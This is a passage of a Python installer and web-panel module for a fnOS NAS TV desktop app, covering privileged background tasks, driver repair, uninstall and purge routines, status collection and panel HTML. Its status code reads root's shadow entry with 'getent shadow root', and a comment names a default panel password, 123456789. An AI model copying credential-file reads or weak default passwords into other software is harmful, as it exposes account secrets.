            cmdline = fh.read().replace(b"\0", b" ").decode("utf-8", "replace")
    except OSError:
        return True                # 读不到就不下结论，宁可认为还活着
    return hint in cmdline


def _read_ops_raw():
    try:
        with open(OPS_PATH, encoding="utf-8") as fh:
            return json.load(fh)
    except (OSError, ValueError):
        return dict(_OPS_IDLE)


def get_ops():
    """读桌面启停状态。

    关键：`running` 不能只看标志位。后台进程被 OOM/kill -9/面板重启干掉时
    没人改回 False，标志位会永远停在 running=True，面板从此一直提示
    「上一个桌面操作还在进行中」，用户再也启停不了桌面（只能手删状态文件）。
    所以带 pid 时核对进程存活，不带 pid 的老状态文件用时间兜底。
    """
    st = _read_ops_raw()
    if not st.get("running"):
        return st
    pid = st.get("pid")
    if pid:
        if _pid_alive(pid, "panel.py"):
            return st
        reason = "上一次桌面操作没有正常结束（后台进程已退出）"
    else:
        # 老版本写下的状态文件没有 pid：按时间兜底，systemctl stop 最坏 2 分钟
        age = time.time() - float(st.get("ts") or 0)
        if age < 300:
            return st
        reason = "上一次桌面操作超时未结束（后台进程已丢失）"
    stale = dict(st)
    stale.update({"running": False, "ok": False, "error": reason,
                  "ts": st.get("ts") or int(time.time())})
    try:
        atomic_write(OPS_PATH, json.dumps(stale, ensure_ascii=False))
    except OSError:
        pass
    return stale


def _spawn_priv_task(root_args, helper_args, raw_log_path):
    """后台执行特权任务：root 直接跑面板子命令，非 root 让 helper 当客户端。

    2.7.83 起非 root 那一路不再 `sudo -n HELPER ...`，而是直接跑 HELPER：
    它以普通身份运行时会自己转发给特权服务（fntv-privd），进程很快退出，
    真正的长任务仍在单元里以 root 跑——面板被应用中心停掉也不会带走它。
    pid 语义也因此变干净了：以前记下来的是 sudo 的 pid，会误判「任务已退出」。
    """
    _rotate_if_big(raw_log_path, 16 * 1024 * 1024, 1)
    raw = open(raw_log_path, "a", encoding="utf-8", buffering=1)
    if am_root():
        cmd = [_python_exe(), os.path.abspath(__file__)] + list(root_args)
    else:
        cmd = [HELPER] + list(helper_args)
    return subprocess.Popen(cmd, stdout=raw, stderr=subprocess.STDOUT,
                            stdin=subprocess.DEVNULL, start_new_session=True)


def desktop_action_async(action):
    """启停桌面放到后台跑：systemctl stop 最坏要 2 分钟，不能堵住 HTTP。"""
    ops = get_ops()
    if ops.get("running"):
        return False, "上一个桌面操作还在进行中，请稍候"
    atomic_write(OPS_PATH, json.dumps(
        {"action": action, "running": True, "ok": False, "error": "",
         "ts": int(time.time())}, ensure_ascii=False))
    proc = _spawn_priv_task(["desktop-op", action], ["desktop", action],
                            RAW_LOG_PATH)
    # 回填 pid 供存活判定。子进程可能已经跑完并把状态写成终态，那就别覆盖。
    cur = _read_ops_raw()
    if cur.get("running") and not cur.get("pid"):
        cur["pid"] = proc.pid
        try:
            atomic_write(OPS_PATH, json.dumps(cur, ensure_ascii=False))
        except OSError:
            pass
    return True, ""


def cmd_desktop_op(args):
    # 先登记自己的 pid：父进程可能在本次写入之前就留下了「running 但无 pid」
    # 的占位状态，只有自己报 pid，异常退出才判得出来。
    atomic_write(OPS_PATH, json.dumps(
        {"action": args.action, "running": True, "pid": os.getpid(),
         "ok": False, "error": "", "ts": int(time.time())}, ensure_ascii=False))
    ok, issue = desktop_action(args.action)
    atomic_write(OPS_PATH, json.dumps(
        {"action": args.action, "running": False, "ok": ok, "error": issue,
         "ts": int(time.time())}, ensure_ascii=False))
    return 0 if ok else 1


# --------------------------------------------- 视频 / 音频驱动（体检 / 安装 / 回滚）

HW_STATE_PATH = os.path.join(PKGVAR, "hw.state")


def _hw_idle():
    return {"action": "", "running": False, "ok": True, "msg": "", "error": "", "ts": 0}


def get_hw_state():
    """读驱动操作状态。带僵尸标志位兜底，理由同 get_ops()：后台进程被 OOM
    或 kill -9 干掉时没人把 running 改回 False，面板会永远显示「进行中」，
    用户从此点不动任何驱动按钮。"""
    st = _hw_idle()
    try:
        with open(HW_STATE_PATH, encoding="utf-8") as fh:
            loaded = json.load(fh)
        if isinstance(loaded, dict):
            st.update(loaded)
    except (OSError, ValueError):
        return st
    if not st.get("running"):
        return st
    pid = st.get("pid")
    if pid and _pid_alive(pid):
        return st
    st.update({"running": False, "ok": False,
               "error": st.get("error") or "上一次驱动操作没有正常结束（后台进程已退出）"})
    try:
        atomic_write(HW_STATE_PATH, json.dumps(st, ensure_ascii=False))
    except OSError:
        pass
    return st


def hw_action_async(action):
    """驱动动作放后台跑：apt 重装要联网，最坏能卡几分钟。"""
    if hw_driver is None:
        return False, "驱动检测模块未加载（%s）" % (HW_IMPORT_ERROR or "未知原因")
    if get_hw_state().get("running"):
        return False, "上一次驱动操作还在进行中，请稍候"
    atomic_write(HW_STATE_PATH, json.dumps(
        {"action": action, "running": True, "ok": False, "msg": "", "error": "",
         "ts": int(time.time())}, ensure_ascii=False))
    proc = _spawn_priv_task(["hw-op", action], ["hw", action], RAW_LOG_PATH)
    try:
        atomic_write(HW_STATE_PATH, json.dumps(
            {"action": action, "running": True, "pid": proc.pid, "ok": False,
             "msg": "", "error": "", "ts": int(time.time())}, ensure_ascii=False))
    except OSError:
        pass
    return True, ""


def cmd_hw_op(action):
    """后台执行驱动动作，结束后把结论写进 hw.state 供面板读取。"""
    atomic_write(HW_STATE_PATH, json.dumps(
        {"action": action, "running": True, "pid": os.getpid(), "ok": False,
         "msg": "", "error": "", "ts": int(time.time())}, ensure_ascii=False))
    ok, msg = False, "未知动作：%s" % action
    try:
        if action == "install":
            ok, msg, _details = hw_driver.repair()
        elif action == "rollback":
            ok, msg = hw_driver.rollback()
        elif action == "check":
            data = hw_driver.detect(force=True)
            ok = bool(data.get("ok"))
            msg = "体检完成：%s" % ("视频与音频驱动都正常" if ok else "发现问题，见下表")
    except Exception as exc:                     # noqa: BLE001
        ok, msg = False, "执行失败：%r" % (exc,)
        log("[驱动] 动作 %s 异常：%r" % (action, exc))
    atomic_write(HW_STATE_PATH, json.dumps(
        {"action": action, "running": False, "ok": ok, "msg": msg,
         "error": "" if ok else msg, "ts": int(time.time())}, ensure_ascii=False))
    log("[驱动] %s 结束：%s %s" % (action, "成功" if ok else "失败", msg))
    return 0 if ok else 1


def ensure_hw_drivers():
    """安装 / 升级流程里的驱动自检与自动修复（首次安装即自动跑）。

    两条硬约定：

    1. **永远返回 True**。驱动修不好不该让整个桌面安装判失败——那样用户连
       桌面都没了，比「硬解回落到软解」严重得多。结论写进 install.log 和
       hw.state，面板上照样能看到红字。
    2. **只在真的不健康时才动手**。每回都无脑 apt 一遍，既会白跑网络，也可能
       把飞牛自己配的私有驱动栈搅乱；先检测、后动手，才敢在升级流程里自动跑。
    """
    if hw_driver is None:
        log("[驱动] 检测模块未加载，跳过驱动自检")
        return True
    try:
        data = hw_driver.detect(force=True)
    except Exception as exc:                     # noqa: BLE001
        log("[驱动] 检测异常：%r，跳过驱动自检" % (exc,))
        return True
    video = data.get("video") or {}
    audio = data.get("audio") or {}
    log("[驱动] 视频：%s" % (video.get("reason") or "状态未知"))
    log("[驱动] 音频：%s" % (audio.get("reason") or "状态未知"))
    if video.get("ok"):
        # 健康时顺手补一份基线备份：以后系统升级把驱动覆盖掉，用户点「回滚」
        # 就有东西可退，不需要事先手动备份过一次。
        hw_driver.ensure_baseline(video)
    else:
        ok, msg = hw_driver.install_video(video)
        log("[驱动] 视频驱动修复%s：%s" % ("成功" if ok else "失败", msg))
    if not audio.get("ok"):
        ok, msg = hw_driver.install_audio(audio)
        log("[驱动] 音频驱动修复%s：%s" % ("成功" if ok else "失败", msg))
    hw_driver.invalidate_cache()
    return True


def start_install_async():
    if get_state().get("state") == "running":
        return False, "已有安装任务在运行"
    os.makedirs(PKGVAR, exist_ok=True)
    # 子进程自己会把 log() 写进 LOG_PATH，这里只兜住未捕获异常，故单独一个文件
    set_state("running", "已排队", 1)
    proc = _spawn_priv_task(["install-now"], ["install"], RAW_LOG_PATH)
    if am_root():
        # 非 root 时由 fntv-install.service 里的 install_now 自己写锁，
        # 面板写的 pid 是 sudo 的，会误判「安装进程已退出」。
        atomic_write(LOCK_PATH, str(proc.pid))
    return True, ""


def _proc_cmdline(pid):
    try:
        with open("/proc/%d/cmdline" % pid, "rb") as fh:
            return fh.read().replace(b"\0", b" ").decode("utf-8", "replace")
    except OSError:
        return ""


def desktop_running(user):
    """电视桌面是否真的跑起来了（只看该用户的进程）。

    用 /proc 扫，不用 pgrep -f：pgrep -f 会命中包装命令本身——命令行里带
    fnos-tv-launcher 的 grep/sed/sh -c 也算，之前排查被它骗过一次。
    所以这里认的是「谁在执行它」：argv[0] 是 python 解释器且某个参数指向
    fnos-tv-launcher，或者 argv[0] 本身就是那个路径。
    """
    if not user:
        return False
    for pid in user_pids_snapshot(user):
        argv = [a for a in _proc_cmdline(pid).split(" ") if a]
        if not argv:
            continue
        head = os.path.basename(argv[0])
        if head == "fnos-tv-launcher":
            return True
        if head.startswith("python") and any(
                os.path.basename(a) == "fnos-tv-launcher" for a in argv[1:]):
            return True
    return False


def wait_desktop_up(user, timeout=40):
    """等桌面进程出现，最多 timeout 秒。返回是否起来。"""
    deadline = time.time() + timeout
    while time.time() < deadline:
        if desktop_running(user):
            return True
        time.sleep(2)
    return desktop_running(user)


def lightdm_last_words(n=6):
    """取 lightdm 日志末尾几行，给「桌面没起来」一个能看懂的原因。"""
    try:
        with open("/var/log/lightdm/lightdm.log", encoding="utf-8", errors="replace") as fh:
            lines = [ln.strip() for ln in fh.readlines() if ln.strip()]
    except OSError:
        return ""
    keep = [ln for ln in lines if ("Failed" in ln or "Error" in ln
                                   or "session" in ln.lower())][-n:]
    return " | ".join(keep)


def install_now():
    conf = read_conf()
    os.makedirs(PKGVAR, exist_ok=True)
    atomic_write(LOCK_PATH, str(os.getpid()))
    # 全新机器上从这一步到桌面画出来要几分钟，期间显示器只有黑屏/控制台。
    # 先把启动画面顶上去，装完（启动 lightdm 之前）再交还 DRM 给 X。
    splash_on = False
    try:
        splash_on = splash_prepare()
    except Exception as exc:                       # noqa: BLE001
        log("安装期启动画面启动失败：%r" % (exc,))
    ok, err = setup(conf)
    if splash_on:
        try:
            splash_end()
        except Exception as exc:                   # noqa: BLE001
            log("安装期启动画面收尾失败：%r" % (exc,))
    if ok:
        try:
            fix_runtime_ownership()
        except Exception as exc:                   # noqa: BLE001
            log("目录属主修复失败：%r" % (exc,))
        # BUG-5：收尾不再整份写回「安装开始那一刻」的配置快照。安装要跑几分
        # 钟，这期间用户已经被强制改过一次密（首装口令是默认值），把旧快照写
        # 回来就会把密码打回 123456789、panel_must_change 也跟着回到 1，用户
        # 桌面一起来就被踢去「重新设置密码」。setup() 本身不改配置项，归一化
        # 已由 apply 落盘；这里只兜「配置文件真的没了」这种极端情况。
        if not os.path.exists(CONF_PATH):
            write_conf(conf)
        set_state("done", "全部完成", 100)
        # 切换桌面后：① greeter 预选会话同步为新桌面（不然后手动登录仍进
        # 旧桌面，真机反馈「切来切去一直都在 LXDE」的根源）；② 重启 lightdm，
        # 旧会话随之结束、新默认会话生效。
        set_greeter_last_session(conf["de"])
        # 装完即进桌面；只有用户明确关掉「开机自启」时才不抢占显示器。
        if conf["autostart"] == "1":
            user = conf.get("user", "")
            # 电视装完必须直接进桌面。以前只发一次 restart 就算完事，真机出过
            # 「装完停在登录框」：那次 lightdm 在会话入口文件还没写回时被拉起，
            # 报 Failed to find session configuration 后退到 greeter，而后来
            # 配置写回来了、进程还挂在 greeter 上，谁也看不出来。
            # 所以这里必须实际验证桌面进程，没起来就再拉一次并说明原因。
            ok_desktop = False
            for attempt in (1, 2):
                run(["systemctl", "restart", "lightdm"], timeout=120)
                if wait_desktop_up(user):
                    ok_desktop = True
                    break
                log("桌面未启动（第 %d 次）：%s" % (attempt, lightdm_last_words() or "无 lightdm 线索"))
            if ok_desktop:
                log("桌面已启动并接管显示器：%s" % user)
            else:
                log("桌面启动失败：登录管理器未能进入电视桌面，详见 /var/log/lightdm/lightdm.log")
            desktop_action("start")
        else:
            log("已关闭开机自启：不启动图形界面，登录管理器保持停止")
            run(["systemctl", "stop", "lightdm"], timeout=120)
        # 装完把入口写成明文端口（http://<NAS>:18620/）。以前这里核对的是
        # 统一网关的上游注册，可网关式入口正是「客户端拿 https 去拼、被自签
        # 证书拦下、点开只有拒绝连接」的源头，现在整条链路改成端口式。
        try:
            if _apply_port_entry():
                log("入口已设为明文端口 http://<host>:%d/" % C_PORTS.PANEL)
            else:
                log("入口改写失败：应用中心里的地址可能仍是网关式")
        except Exception as exc:                   # noqa: BLE001
            log("入口改写异常：%r" % (exc,))
    else:
        set_state("failed", "安装失败", 0, err)
    return 0 if ok else 1


def cmd_splash(action):
    """手动验启动画面：start 占屏，status 看是否占着，stop 收回。"""
    if action == "start":
        return 0 if splash_begin() else 1
    if action == "stop":
        splash_end()
        return 0
    print("running" if plymouth_active() else "not-running")
    return 0


def cmd_purge_plan():
    """输出彻底卸载要清理的软件包列表，每行一个。

    供 uninstall_init 在应用文件被删除前读取并固化到独立执行器中。
    配置缺失或 de 不可识别时输出全量清单——宁可多卸也不要什么都不卸。
    """
    seen = list(DE_MAP["tv"][1])
    for pkg in seen + AUDIO_PKGS:
        print(pkg)
    for pkg in DE_EXTRA_PKGS:
        if pkg not in seen:
            print(pkg)
    return 0


PRIV_FILE_PATHS = [
    "/etc/sudoers.d/fnos-desktop",
    "/usr/lib/fntv",
    "/run/fntv",
    "/var/lib/fnos-desktop/home",
]
PRIV_UNITS = ["fnos-desktop-panel.service", "fntv-install.service",
              "fntv-desktop@.service", "fntv-hw@.service",
              "fntv-autostart@.service", "fntv-desktop-apply.service",
              "fntv-privd.service"]
# 桌面会话内的服务（2.7.83）：装在 /etc/systemd/user，由 fntv-session.target
# 分组启停。卸载时要先把各用户的会话组停下再删文件——它们没有 [Install]，
# 删了文件不等于停掉正在跑的进程。
USER_UNITS = ["fntv-session.target", "fntv-side@.service",
              "fntv-voice@.service", "fntv-remote.service"]
USER_UNITS_DIR = "/etc/systemd/user"


def stop_all_fntv_user_sessions():
    """把所有登录用户的 fntv-session.target 停掉（卸载/升级时用，尽力而为）。

    用 `systemctl --user -M <user>@`：root 面前没有「自己的 user manager」，
    只能借每个 runtime 目录对应的用户去停。用户没登录（没有 /run/user/<uid>）
    就不用管——没有会话也就没有服务。
    """
    try:
        uids = [d for d in os.listdir("/run/user") if d.isdigit()]
    except OSError:
        uids = []
    for uid in uids:
        name = ""
        try:
            with open("/etc/passwd", encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    parts = line.split(":")
                    if len(parts) > 3 and parts[2] == uid:
                        name = parts[0]
                        break
        except OSError:
            continue
        if not name:
            continue
        run(["systemctl", "--user", "-M", "%s@" % name, "stop",
             "fntv-session.target"], timeout=30)
        run(["systemctl", "--user", "-M", "%s@" % name, "daemon-reload"],
            timeout=30)


def remove_privileged_integration():
    """卸载时撤掉特权分离留下的系统文件（幂等，只删本应用自己的东西）。"""
    if not am_root():
        return
    stop_all_fntv_user_sessions()
    for unit in PRIV_UNITS:
        if "@" in unit:
            continue
        systemctl("disable", "--now", unit, timeout=120)
    for unit in PRIV_UNITS:
        path = os.path.join("/etc/systemd/system", unit)
        if os.path.exists(path):
            try:
                os.unlink(path)
            except OSError:
                pass
    for unit in USER_UNITS:
        path = os.path.join(USER_UNITS_DIR, unit)
        if os.path.exists(path):
            try:
                os.unlink(path)
            except OSError:
                pass
    for path in PRIV_FILE_PATHS:
        if os.path.isdir(path):
            shutil.rmtree(path, ignore_errors=True)
        elif os.path.exists(path):
            try:
                os.unlink(path)
            except OSError:
                pass
    # 数据库专用角色：口令文件一并删掉
    try:
        run(["su", "-", "postgres", "-c",
             'psql -d postgres -q -c "DROP ROLE IF EXISTS fntv_gw;"'],
            timeout=30)
    except Exception as exc:                       # noqa: BLE001
        log("删除数据库角色失败：%r" % (exc,))
    systemctl("daemon-reload", timeout=60)
    log("特权 helper / sudoers / 单元 / 目录 已清理")


def purge():
    de_pkgs = list(DE_MAP["tv"][1])
    log("开始彻底卸载：关闭桌面并移除相关软件包（桌面=tv）")
    # 先停面板：它降权后仍持有 @appdata 的写权限，后删目录更干净
    systemctl("disable", "--now", "fnos-desktop-panel.service", timeout=120)
    systemctl("disable", "lightdm", timeout=120)
    systemctl("set-default", "multi-user.target", timeout=60)
    desktop_action("stop")
    # 启动画面是系统级改动（主题目录 + plymouthd.conf + plymouth-quit 的
    # drop-in），不能跟着 SHIP_PATHS 走，单独还原成安装前的主题。
    try:
        restore_plymouth_theme()
    except Exception as exc:  # noqa: BLE001
        log("还原启动画面失败：%r" % (exc,))
    # 系统级修复项与自 ship 文件都按 SHIP_PATHS / SYS_PATHS 两份清单清，
    # 别再在这里手抄一份——1.9.x 的手抄清单漏过 TV_VOLUME_MODULE、
    # 三个后端目录、语音脚本，卸载后 /usr/local/bin 一直留着它们。
    for path in SYS_PATHS:
        if os.path.exists(path):
            os.unlink(path)
            log("清理系统修复项 %s" % path)
    run(["systemctl", "daemon-reload"], timeout=60)
    remove_privileged_integration()
    for path in SHIP_PATHS:
        if os.path.isdir(path):
            shutil.rmtree(path, ignore_errors=True)
            log("清理自 ship 目录 %s" % path)
        elif os.path.exists(path):
            os.unlink(path)
            log("清理自 ship 文件 %s" % path)
    targets = []
    for pkg in de_pkgs + AUDIO_PKGS + DE_EXTRA_PKGS:
        if pkg not in targets:
            targets.append(pkg)
    for pkg in targets:
        if pkg_installed(pkg):
            log("卸载软件包 %s ..." % pkg)
            run(["apt-get", "purge", "-y", pkg], timeout=1800)
    # 元包（如 xfce4）purge 后其依赖仍被标记为「自动安装」，
    # 单次 autoremove 常常清不干净（每轮会解锁新的孤儿），所以循环到稳定为止。
    # 判定用 apt 硬编码的英文 "Remv "/"Purg " 行，不能用 "0 upgraded"
    # ——apt 的摘要行受 locale 影响，这里 run() 的 LC_ALL 不一定是英文。
    for _ in range(8):
        rc, out = run(["apt-get", "autoremove", "-y", "--purge"], timeout=1800)
        if rc != 0:
            log("autoremove 结束 rc=%s" % rc)
            log(out[-800:])
        pending = [ln for ln in out.splitlines()
                   if ln.startswith("Remv ") or ln.startswith("Purg ")]
        if not pending:
            break
        log("autoremove 本轮移除 %d 个包，继续检查孤儿依赖 ..." % len(pending))
    leftover = [p for p in targets if pkg_installed(p)]
    if leftover:
        log("以下软件包未能卸载：%s" % " ".join(leftover))
    else:
        log("桌面与声音相关软件包已全部卸载。")
    set_state("idle", "已彻底卸载", 0)
    log("彻底卸载完成。")
    return True


# ---------------------------------------------------------------- 状态汇总

_ROOT_STATUS_CACHE = {"at": 0.0, "data": {}}


def _root_status_impl():
    """只在 root 下能读到的四项状态（helper 与安装期共用同一份实现）。

    用户已拍板：这四项不删除，由 helper 返回内容继续展示。
    """
    conf = read_conf()
    user = conf.get("user") or detect_user()
    a_state = audio_state(user)
    sinks = list(a_state.get("sinks") or [])
    try:
        shadow = subprocess.run(["getent", "shadow", "root"],
                                stdout=subprocess.PIPE, timeout=8).stdout.decode()
        root_has_pw = not shadow.strip().split(":")[1].startswith(("!", "*"))
    except Exception:                              # noqa: BLE001
        root_has_pw = False
    return {"root_has_pw": bool(root_has_pw),
            "login_diag": login_diagnostics(user),
            "audio_state": a_state,
            "sinks": sinks}


def root_status(max_age=30):
    """helper 返回的 root 专有状态，带缓存（状态页每 2 秒轮询，不能每次都 sudo）。"""
    now = time.time()
    data = _ROOT_STATUS_CACHE.get("data") or {}
    if data and now - float(_ROOT_STATUS_CACHE.get("at") or 0) < max_age:
        return data
    if am_root():
        try:
            data = _root_status_impl()
        except Exception as exc:                   # noqa: BLE001
            log("root 状态采集失败：%r" % (exc,))
            data = {}
    else:
        got = helper_json("status", timeout=40, default=None)
        data = got if isinstance(got, dict) else {}
    if data:
        _ROOT_STATUS_CACHE.update({"at": now, "data": data})
    return data


def collect_status():
    conf = read_conf()
    de = "tv"
    de_pkgs = DE_MAP[de][1]
    de_ready = all(pkg_installed(p) for p in de_pkgs)
    de_session = de_session_ready(de)
    de_files_missing = de_runtime_missing(de)
    runtime_missing = session_runtime_ok()
    base_ready = pkg_installed("lightdm") and pkg_installed("xserver-xorg")

    sd_ok = systemd_probe()
    if sd_ok:
        lightdm_active = is_active("lightdm")
        lightdm_enabled = is_enabled("lightdm")
        lightdm_state = _lightdm_state()
        stop_issue = desktop_stop_issue()
        default_target = run(["systemctl", "get-default"], timeout=8)[1].strip()
    else:
        lightdm_active = False
        lightdm_enabled = False
        lightdm_state = "systemd-unresponsive"
        stop_issue = ("系统管理接口(systemd)无响应，无法查询或控制桌面，"
                      "需重启 NAS 才能恢复。")
        default_target = "unknown"

    running_de = get_running_desktop()
    sessions = []
    if sd_ok:
        rc, out = run(["loginctl", "list-sessions", "--no-legend"], timeout=8)
        if rc == 0:
            seen = {}
            for line in out.strip().splitlines():
                parts = line.split()
                if len(parts) < 3:
                    continue
                # 第 4 列是 SEAT。tty 残骸（State=closing，Seat 为空）在这里
                # 只剩 3 列；以前不看这一列，面板会把同一个用户连列 11 遍，
                # 看着像"会话泄漏"，实际是 logind 没回收的 tty 壳子。
                seat = parts[3] if len(parts) > 3 else ""
                if not seat:
                    continue
                # 同一个用户在多 VT 上开多个会话也只报一条，界面上"当前会话"
                # 要的是人和桌面，不是 session id 清单。
                seen.setdefault(parts[2], {"session": parts[0], "uid": parts[1],
                                           "user": parts[2], "seat": seat})
            sessions = list(seen.values())

    root_st = root_status()
    sinks = list(root_st.get("sinks") or [])
    root_has_pw = bool(root_st.get("root_has_pw"))

    return {
        "app": APP, "version": _detect_version(),
        "conf": redact_conf(conf),
        "panel_pwd_set": bool(conf.get("panel_pwd")),
        "panel_must_change": bool(
            norm_bool(conf.get("panel_must_change"), "0") == "1"
            or (conf.get("panel_pwd") or "") in ("", DEFAULT_PANEL_PWD)),
        "de_label": DE_MAP[de][0] if de in DE_MAP else de,
        "de_ready": bool(de_ready),
        "de_session": bool(de_session),
        "de_session_file": DE_SESSION_FILE.get(de, ""),
        "de_session_id": de_session_id(de),
        "de_files_missing": de_files_missing,
        "session_runtime_missing": runtime_missing,
        "tv_launcher_ready": (de == "tv") and tv_launcher_ready(),
        "running_de": running_de,
        "de_mismatch": bool(running_de) and running_de != de,
        "login_diag": root_st.get("login_diag") or [],
        "base_ready": bool(base_ready),
        "audio_ready": audio_ready(),
        "audio_sinks": sinks,
        "lightdm_active": lightdm_active,
        "lightdm_enabled": lightdm_enabled,
        "lightdm_state": lightdm_state,
        "stop_issue": stop_issue,
        "systemd_ok": sd_ok,
        "default_target": default_target,
        "sessions": sessions,
        "lightdm_pullers": lightdm_pullers(),
        "root_has_password": root_has_pw,
        "locale_ok": "zh_CN.utf8" in run(["locale", "-a"], timeout=10)[1],
        "home_ok": user_home_writable(conf["user"]),
        "audio_state": root_st.get("audio_state") or {},
        "install": get_state(),
        "apt_issue": tail_apt_issue(),
        "ops": get_ops(),
        # 驱动体检结果很贵（子进程 + dpkg -V 约 1 秒），绝不放进这个每 2 秒
        # 轮询一次的接口；这里只回「上一次体检的缓存」和后台动作的状态。
        "hw": get_hw_state(),
        "hw_last": (hw_driver.cached() if hw_driver is not None else None),
        "hw_available": hw_driver is not None,
        "log": tail_log(30),
    }


# ---------------------------------------------------------------- HTTP 面板

PAGE = """<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>飞牛TV桌面</title>
<style>
*{box-sizing:border-box}
body{margin:0;font:14px/1.6 -apple-system,"PingFang SC","Microsoft YaHei",sans-serif;
 background:#f5f6f8;color:#222;padding:18px}
h1{font-size:19px;margin:0 0 4px}
.sub{color:#777;font-size:12px;margin-bottom:16px}
.card{background:#fff;border:1px solid #e3e5e8;border-radius:8px;padding:16px;margin-bottom:14px}
.card h2{font-size:15px;margin:0 0 12px;padding-left:8px;border-left:3px solid #2b7de9}
.row{display:flex;flex-wrap:wrap;gap:12px;align-items:center;margin-bottom:10px}
.row:last-child{margin-bottom:0}
label{min-width:110px;color:#555}
select,input[type=text],input[type=password]{padding:6px 8px;border:1px solid #ccc;border-radius:4px;
 font-size:13px;min-width:190px;background:#fff}
button{padding:7px 16px;border:0;border-radius:4px;background:#2b7de9;color:#fff;
 font-size:13px;cursor:pointer}
button.ghost{background:#fff;color:#2b7de9;border:1px solid #2b7de9}
button.danger{background:#d9534f}
button:disabled{opacity:.5;cursor:not-allowed}
.badge{display:inline-block;padding:2px 10px;border-radius:10px;font-size:12px;color:#fff}
.b-on{background:#28a745}.b-off{background:#999}.b-busy{background:#f0ad4e}
table{width:100%;border-collapse:collapse;font-size:13px}
td{padding:5px 8px;border-bottom:1px solid #f0f0f0}
td:first-child{color:#777;width:170px}
pre{background:#1e1e1e;color:#d6d6d6;padding:12px;border-radius:6px;max-height:260px;
 overflow:auto;font-size:12px;white-space:pre-wrap;word-break:break-all;margin:0}
.bar{height:8px;background:#eee;border-radius:4px;overflow:hidden;flex:1;min-width:160px}
.bar>i{display:block;height:100%;background:#2b7de9;width:0;transition:width .3s}
.hint{color:#888;font-size:12px;margin-top:8px}
.warn{background:#fff8e1;border:1px solid #ffe08a;border-radius:6px;padding:10px;
 font-size:13px;margin-bottom:14px}
#msg{margin-top:10px;font-size:13px;min-height:20px}
.ok{color:#28a745}.er{color:#d9534f}
.chat{max-height:340px;overflow:auto;background:#fafbfc;border:1px solid #e8eaed;
 border-radius:6px;padding:10px;font-size:13px}
.chat .q{color:#2b7de9;font-weight:600;margin:8px 0 3px}
.chat .q:first-child{margin-top:0}
.chat .a{white-space:pre-wrap;margin:0 0 12px;color:#222}
.chat .meta{color:#999;font-size:11px;margin:-8px 0 12px}
.tabs{display:flex;flex-wrap:wrap;gap:8px;margin:0 0 16px}
.tabs .tab{background:#fff;color:#444;border:1px solid #dcdfe3;border-radius:18px;padding:6px 16px}
.tabs .tab.on{background:#2b7de9;color:#fff;border-color:#2b7de9}
.card[data-tab]{display:none}
.card[data-tab].on{display:block}

/* 首页 5×4 网格（拖动摆放）：比例跟电视一样，拖完松手即存 */
.ly-grid{position:relative;width:100%;max-width:720px;aspect-ratio:5/4;margin:10px 0 4px;
  background:#0d1520;border:1px solid #2a3242;border-radius:14px;padding:8px;
  box-sizing:border-box;user-select:none;-webkit-user-select:none;touch-action:none;overflow:hidden}
.ly-cells{position:absolute;inset:8px;display:grid;grid-template-columns:repeat(5,1fr);
  grid-template-rows:repeat(4,1fr);gap:4px}
.ly-cell{background:rgba(255,255,255,.035);border:1px dashed rgba(255,255,255,.08);border-radius:9px}
.ly-tile{position:absolute;box-sizing:border-box;padding:3px;cursor:grab;transition:left .12s,top .12s}
.ly-tile.drag{cursor:grabbing;transition:none;z-index:5}
.ly-in{width:100%;height:100%;border-radius:11px;background:#26313f;border:1px solid #3a4658;
  display:flex;flex-direction:column;align-items:center;justify-content:center;gap:2px;
  font-size:12px;color:#dfe6f0;text-align:center;overflow:hidden;padding:4px;box-sizing:border-box}
.ly-tile.plugin .ly-in{background:#1e2c3a;border-color:#3c6b86}
.ly-in b{font-weight:600;max-width:100%;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.ly-in span{color:#8aa0b6;font-size:11px}
</style></head><body>
<h1>飞牛TV桌面</h1>
<div class="sub">安装 / 卸载图形桌面，配置中文输入法与桌面声音，控制桌面启停与开机自启</div>

<div class="tabs" id="tabs">
  <button class="tab on" data-tab="basic">基础与桌面</button>
  <button class="tab" data-tab="media">影视TV</button>
  <button class="tab" data-tab="apps">应用 / 直播 / 语音</button>
  <button class="tab" data-tab="plugins">插件</button>
  <button class="tab" data-tab="diag">诊断</button>
</div>


<div class="card" data-tab="basic">
  <h2>桌面控制</h2>
  <div class="row">
    <label>当前状态</label><span id="st" class="badge b-off">读取中</span>
    <span id="auto" class="badge b-off">自启读取中</span>
    <span id="tgt" class="sub"></span>
  </div>
  <div class="row">
    <label>立即操作</label>
    <button id="btnStart">开启桌面</button>
    <button id="btnStop" class="ghost">关闭桌面</button>
    <button id="btnAuto" class="ghost">切换开机自启</button>
  </div>
  <div class="row">
    <label>当前会话</label><span id="sess" class="sub">-</span>
  </div>
  <div id="msg"></div>
</div>

<div class="card" data-tab="basic">
  <h2>显示模式</h2>
  <div class="row">
    <label>当前</label><span id="dpCur" class="badge b-off">读取中</span>
    <span id="dpAuto" class="sub"></span>
  </div>
  <div class="row">
    <label>切到</label>
    <select id="dpMode" style="min-width:260px"></select>
    <button id="dpSave">应用</button>
    <span id="dpMsg" class="sub"></span>
  </div>
  <p class="hint">默认「自动」：只在 16:9 里选，且刷新率 ≥50Hz 的档位中取面积最大的一个 —— 4K60 的屏自动上 4K，4K 只有 30Hz 的屏自动退回 1080p60（低刷下光标和翻页会明显拖）。
    切换立即生效，下次开机也照这个走；选「不调整」则谁都不许改当前模式。想回到以前的画面就选 <code>1920x1080 @ 60Hz</code>。</p>
</div>

<div class="card" data-tab="apps">
  <h2>AI 助手</h2>
  <div class="row">
    <label>状态</label><span id="aiSt" class="badge b-off">读取中</span>
    <span id="aiNote" class="hint"></span>
  </div>
  <div class="row"><label>启用</label>
    <select id="aiEnabled" style="min-width:200px">
      <option value="1">开（电视上可以说「问一下…」）</option>
      <option value="0">关（不填接口也能关，插件联网照旧）</option>
    </select>
    <span class="hint">关掉后语音问答直接回「已关闭」，不再请求接口；桌面插件走自己的网络，不受这里影响</span></div>
  <div class="row"><label>接口地址</label>
    <input type="text" id="aiBase" placeholder="https://api.openai.com/v1"
           style="flex:1;min-width:280px">
    <span class="hint">OpenAI 兼容即可，填到 /v1 为止</span></div>
  <div class="row"><label>API 密钥</label>
    <input type="password" id="aiKey" placeholder="留空=不改" style="flex:1;min-width:280px">
    <span class="hint" id="aiKeyHint"></span></div>
  <div class="row"><label>模型</label>
